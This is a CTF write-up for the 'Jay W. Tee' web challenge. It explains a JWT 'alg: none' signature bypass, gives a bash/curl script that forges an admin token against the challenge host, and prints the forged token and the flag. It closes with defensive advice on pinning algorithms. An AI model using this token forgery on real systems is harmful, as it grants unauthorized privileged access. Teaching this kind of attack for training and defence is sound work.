# Jay. W. Tee · web · 200 pts

> **Archive Writeup** — detailed/educational (Markdown only; no `.tex`/`.pdf`, ADR-0003).

**Flag:** `boroCTF{n0_s1gn4tur3_n0_pr0bl3m^^}`

## Challenge

> Mr. Jay W. Tee seems to think his website is pretty secure.

**Remote:** https://lt560zwl9uv6.boroctf.com/

No handout files — web-only, black-box.

## Recon

The challenge name is a phonetic spelling of **JWT** (JSON Web Token) — that alone is the primary signal.

Visiting the site presents a login form with the hint "Any credentials will work." A POST to the login endpoint with any username/password returns a `302 /dashboard` redirect and sets an **HttpOnly `token` cookie** containing a JWT.

Decoding the JWT (base64url-decode each `.`-separated part):

- **Header:** `{"alg":"HS256","typ":"JWT"}`
- **Payload:** `{"username":"guest","role":"guest"}`

Navigating to `/admin` with the guest token returns:

```
Access denied. Admins only.
```

The flag is rendered on `/admin` only when `role == "admin"` in the verified token.

## Vulnerability / key insight

The server accepts the **`alg: none` algorithm** — a well-known JWT vulnerability (CVE-class: "algorithm confusion / none algorithm bypass"). The JWT specification allows a special `none` algorithm value meaning *no signature is required*. Vulnerable implementations parse the algorithm from the token header and then **skip signature verification when `alg` is `none`**, trusting the payload without any cryptographic check.

The attack is:

1. Craft a header with `"alg":"none"`.
2. Set the payload with an elevated role: `"role":"admin"`.
3. Base64url-encode both parts, concatenate as `<header>.<payload>.` (note the trailing dot — the signature field is the empty string).
4. Send the forged token as the `token` cookie.

Because no secret key is involved, any attacker can fabricate arbitrary payloads. The server, seeing `alg: none`, accepts the unsigned token at face value.

**General lesson:** Never trust the `alg` field from the token header to select verification logic. A correct implementation must *whitelist* the expected algorithm server-side and reject `none` outright. Libraries like PyJWT require `algorithms=["HS256"]` to be passed explicitly; omitting it (or passing `algorithms=["none"]`) opens this exact hole.

Variants of the bypass worth knowing: the algorithm string may be case-insensitive (`None`, `NONE`, `nOnE` — the findings confirmed all work here).

## Exploitation

The exploit is a short shell one-liner using `python3` for base64url encoding and `curl` to hit `/admin`:

```bash
#!/bin/bash
b64url() { python3 -c "import base64,sys; print(base64.urlsafe_b64encode(sys.argv[1].encode()).rstrip(b'=').decode())" "$1"; }
H=$(b64url '{"alg":"none","typ":"JWT"}')
P=$(b64url '{"username":"guest","role":"admin"}')
TOKEN="$H.$P."
curl -s https://lt560zwl9uv6.boroctf.com/admin -H "Cookie: token=$TOKEN" | grep -oE 'boroCTF\{[^}]*\}'
```

Step by step:

1. `b64url` encodes a string to base64url (URL-safe alphabet, no `=` padding).
2. `H` = base64url of `{"alg":"none","typ":"JWT"}` → `eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0`
3. `P` = base64url of `{"username":"guest","role":"admin"}` → `eyJ1c2VybmFtZSI6Imd1ZXN0Iiwicm9sZSI6ImFkbWluIn0`
4. `TOKEN` = `<H>.<P>.` (empty signature — the third segment is absent but the trailing `.` is required).
5. `curl` fetches `/admin` with the forged cookie; `grep` extracts the flag.

The forged token accepted by the server:

```
eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VybmFtZSI6Imd1ZXN0Iiwicm9sZSI6ImFkbWluIn0.
```

Running `solve.sh` prints the flag directly. Self-verified twice with clean reproduction.

## Flag & lesson

```
boroCTF{n0_s1gn4tur3_n0_pr0bl3m^^}
```

**Why it worked:** The server read `"alg":"none"` from the attacker-controlled token header and skipped signature verification entirely, accepting a payload the attacker wrote. This is a textbook `alg: none` JWT bypass — one of the most commonly tested JWT vulnerabilities in CTFs and real-world audits.

**Takeaway for defenders:** Always pin the accepted algorithm on the server side (`algorithms=["HS256"]`); never let the client dictate which algorithm to use. Reject any token with `alg: none` or an unexpected algorithm before attempting verification.
